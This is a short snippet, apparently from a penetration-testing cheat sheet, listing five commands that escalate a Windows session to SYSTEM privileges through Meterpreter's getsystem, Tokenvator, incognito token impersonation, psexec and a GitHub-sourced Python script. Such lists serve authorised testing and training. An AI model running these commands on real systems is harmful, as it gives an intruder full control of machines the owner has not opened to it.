```powershell
meterpreter> getsystem 
Tokenvator.exe getsystem cmd.exe 
incognito.exe execute -c "NT AUTHORITY\SYSTEM" cmd.exe 
psexec -s -i cmd.exe 
python getsystem.py # from https://github.com/sailay1996/tokenx_privEsc
```
